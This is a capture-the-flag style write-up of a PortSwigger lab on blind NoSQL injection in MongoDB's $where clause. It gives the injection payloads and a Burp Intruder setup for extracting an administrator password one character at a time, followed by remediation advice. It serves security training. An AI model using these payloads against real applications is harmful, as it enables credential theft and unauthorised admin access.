# Lab: Exploiting NoSQL Injection to Extract Data

**Category:** NoSQL Injection
**Difficulty:** Practitioner
**Lab link:** [Exploiting NoSQL injection to extract data](https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-extract-data)

## Overview

The `/user/lookup?user=` endpoint queries MongoDB with the supplied username. By injecting JavaScript conditions via string injection, the administrator's password can be extracted character by character using boolean-based blind technique.

## Key Concepts

- **String injection in MongoDB `$where`:** The user parameter is embedded inside a JavaScript expression evaluated by MongoDB. Breaking out of the string with `'` allows appending arbitrary JS conditions.
- **Boolean-based blind extraction:** Inject `&&this.password[i]=='x'` — if the character matches, MongoDB returns the administrator document; if not, it returns nothing.
- **`&&` must be URL-encoded:** In a URL query string, `&` is a parameter separator. Using raw `&&` splits the query and breaks the injection. Must encode as `%26%26`.
- **`||` returns first document:** `'||'1'=='1` makes the condition always true and returns the first document in the collection (administrator), regardless of the username supplied.

## Attack Flow

### Step 1 — Confirm injection

```
/user/lookup?user=wiener'||'1'=='1
```

Returns administrator (first document in DB) → injection confirmed.

### Step 2 — Verify character extraction works

```
/user/lookup?user=wiener'||this.password[0]=='p
```

Returns wiener (since `peter` starts with `p`) → character extraction via `this.password[i]` works.

### Step 3 — Extract administrator password character by character

Use `&&` (URL-encoded as `%26%26`) so the administrator document is only returned when the character matches:

```
/user/lookup?user=administrator'%26%26this.password[0]=='a
```

If the administrator document is returned → character at index 0 is `a`.
If error → wrong character.

### Step 4 — Automate with Burp Intruder (Sniper)

Payload position on the character value:

```
/user/lookup?user=administrator'%26%26this.password[0]=='§a§
```

- Payload: `a-z`, `0-9`
- Grep match: `administrator` in response body → marks correct character
- Repeat for each index `[0]`, `[1]`, `[2]`... until full password recovered

### Step 5 — Log in and delete carlos

Use the extracted password to log in as administrator, then navigate to `/admin` and delete carlos.

## Remediation

- Never embed user input directly into MongoDB `$where` JavaScript expressions.
- Validate that string fields are plain strings — reject `'`, `%26`, and other operator characters.
- Use parameterised queries or ODM methods that prevent JS evaluation.
